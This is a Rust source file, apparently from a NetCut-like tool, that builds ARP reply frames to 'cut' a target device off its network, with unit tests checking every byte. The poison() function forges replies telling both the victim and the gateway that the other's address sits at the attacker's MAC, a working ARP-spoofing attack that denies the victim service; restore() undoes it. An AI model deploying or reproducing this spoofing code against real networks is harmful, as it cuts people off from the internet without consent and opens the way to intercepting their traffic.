//! ARP reply frames for the cut feature. Pure byte building, no I/O, so every
//! byte of what goes on the wire is checked by unit tests.
//!
//! A cut works like NetCut: this computer tells the target that the gateway's
//! address is at this computer's MAC, and tells the gateway that the target's
//! address is at this computer's MAC. Nothing is forwarded afterwards, so the
//! target's traffic reaches neither the gateway nor the internet.

use std::net::Ipv4Addr;

use crate::utils::mac::MacAddr;

/// Ethernet header (14) + ARP for IPv4 over Ethernet (28).
pub const FRAME_LEN: usize = 42;

const ETHERTYPE_ARP: [u8; 2] = [0x08, 0x06];
const HTYPE_ETHERNET: [u8; 2] = [0x00, 0x01];
const PTYPE_IPV4: [u8; 2] = [0x08, 0x00];
const HLEN_ETHERNET: u8 = 6;
const PLEN_IPV4: u8 = 4;
const OPER_REPLY: [u8; 2] = [0x00, 0x02];

/// Builds one ARP reply, "`sender_ip` is at `sender_mac`", addressed to `dst_mac`.
///
/// The Ethernet source is always this computer's own address (`ether_src`). The
/// ARP payload may claim another address; that difference is what makes the
/// reply a poison (payload = this computer) or a restoration (payload = the real
/// owner) while switches keep seeing where the frame really came from.
pub fn arp_reply(
    ether_src: MacAddr,
    dst_mac: MacAddr,
    sender_mac: MacAddr,
    sender_ip: Ipv4Addr,
    target_mac: MacAddr,
    target_ip: Ipv4Addr,
) -> [u8; FRAME_LEN] {
    let mut f = [0u8; FRAME_LEN];
    f[0..6].copy_from_slice(&dst_mac.0);
    f[6..12].copy_from_slice(&ether_src.0);
    f[12..14].copy_from_slice(&ETHERTYPE_ARP);
    f[14..16].copy_from_slice(&HTYPE_ETHERNET);
    f[16..18].copy_from_slice(&PTYPE_IPV4);
    f[18] = HLEN_ETHERNET;
    f[19] = PLEN_IPV4;
    f[20..22].copy_from_slice(&OPER_REPLY);
    f[22..28].copy_from_slice(&sender_mac.0);
    f[28..32].copy_from_slice(&sender_ip.octets());
    f[32..38].copy_from_slice(&target_mac.0);
    f[38..42].copy_from_slice(&target_ip.octets());
    f
}

/// The four addresses that define one cut: this computer, the target and the
/// gateway of the target's network.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct Cut {
    pub attacker: MacAddr,
    pub victim_ip: Ipv4Addr,
    pub victim_mac: MacAddr,
    pub gateway_ip: Ipv4Addr,
    pub gateway_mac: MacAddr,
}

impl Cut {
    /// Frames that point both sides at this computer. Sent again every second
    /// while the cut is on, because ARP caches forget.
    pub fn poison(&self) -> [[u8; FRAME_LEN]; 2] {
        [
            // To the target: "the gateway's address is at my MAC".
            arp_reply(self.attacker, self.victim_mac, self.attacker, self.gateway_ip, self.victim_mac, self.victim_ip),
            // To the gateway: "the target's address is at my MAC".
            arp_reply(self.attacker, self.gateway_mac, self.attacker, self.victim_ip, self.gateway_mac, self.gateway_ip),
        ]
    }

    /// Frames that put the true owners back into both ARP caches. Sent when the
    /// cut is lifted, when the app exits and on the next start after a crash.
    pub fn restore(&self) -> [[u8; FRAME_LEN]; 2] {
        [
            // To the target: "the gateway's address is at the gateway's MAC".
            arp_reply(self.attacker, self.victim_mac, self.gateway_mac, self.gateway_ip, self.victim_mac, self.victim_ip),
            // To the gateway: "the target's address is at the target's MAC".
            arp_reply(self.attacker, self.gateway_mac, self.victim_mac, self.victim_ip, self.gateway_mac, self.gateway_ip),
        ]
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn cut() -> Cut {
        Cut {
            attacker: "DC:F8:B9:00:00:01".parse().unwrap(),
            victim_ip: "192.168.1.50".parse().unwrap(),
            victim_mac: "AA:BB:CC:DD:EE:50".parse().unwrap(),
            gateway_ip: "192.168.1.1".parse().unwrap(),
            gateway_mac: "AA:BB:CC:DD:EE:01".parse().unwrap(),
        }
    }

    #[test]
    fn poison_tells_both_sides_the_other_is_at_this_computer() {
        let c = cut();
        let [to_victim, to_gateway] = c.poison();

        // Ethernet: to the victim, from this computer, ARP.
        assert_eq!(&to_victim[0..6], &c.victim_mac.0);
        assert_eq!(&to_victim[6..12], &c.attacker.0);
        assert_eq!(&to_victim[12..14], &[0x08, 0x06]);
        // ARP: Ethernet/IPv4, reply, "192.168.1.1 is at DC:F8:B9:00:00:01".
        assert_eq!(&to_victim[14..22], &[0, 1, 0x08, 0x00, 6, 4, 0, 2]);
        assert_eq!(&to_victim[22..28], &c.attacker.0);
        assert_eq!(&to_victim[28..32], &[192, 168, 1, 1]);
        assert_eq!(&to_victim[32..38], &c.victim_mac.0);
        assert_eq!(&to_victim[38..42], &[192, 168, 1, 50]);

        // To the gateway: "192.168.1.50 is at DC:F8:B9:00:00:01".
        assert_eq!(&to_gateway[0..6], &c.gateway_mac.0);
        assert_eq!(&to_gateway[6..12], &c.attacker.0);
        assert_eq!(&to_gateway[20..22], &[0, 2]);
        assert_eq!(&to_gateway[22..28], &c.attacker.0);
        assert_eq!(&to_gateway[28..32], &[192, 168, 1, 50]);
        assert_eq!(&to_gateway[32..38], &c.gateway_mac.0);
        assert_eq!(&to_gateway[38..42], &[192, 168, 1, 1]);
    }

    #[test]
    fn restore_names_the_real_owner_but_still_leaves_from_this_computer() {
        let c = cut();
        let [to_victim, to_gateway] = c.restore();

        // Ethernet source stays ours so switch tables do not flap.
        assert_eq!(&to_victim[6..12], &c.attacker.0);
        assert_eq!(&to_victim[0..6], &c.victim_mac.0);
        assert_eq!(&to_victim[22..28], &c.gateway_mac.0, "payload names the gateway");
        assert_eq!(&to_victim[28..32], &[192, 168, 1, 1]);
        assert_eq!(&to_victim[32..42], &[0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0x50, 192, 168, 1, 50]);

        assert_eq!(&to_gateway[6..12], &c.attacker.0);
        assert_eq!(&to_gateway[22..28], &c.victim_mac.0, "payload names the target");
        assert_eq!(&to_gateway[28..32], &[192, 168, 1, 50]);
        assert_eq!(&to_gateway[38..42], &[192, 168, 1, 1]);
    }

    #[test]
    fn every_frame_is_exactly_one_arp_reply() {
        let c = cut();
        for f in c.poison().into_iter().chain(c.restore()) {
            assert_eq!(f.len(), FRAME_LEN);
            assert_eq!(&f[12..14], &ETHERTYPE_ARP);
            assert_eq!(u16::from_be_bytes([f[20], f[21]]), 2, "ARP reply");
            // Unicast to a single device, never broadcast.
            assert_eq!(f[0] & 1, 0);
        }
    }
}
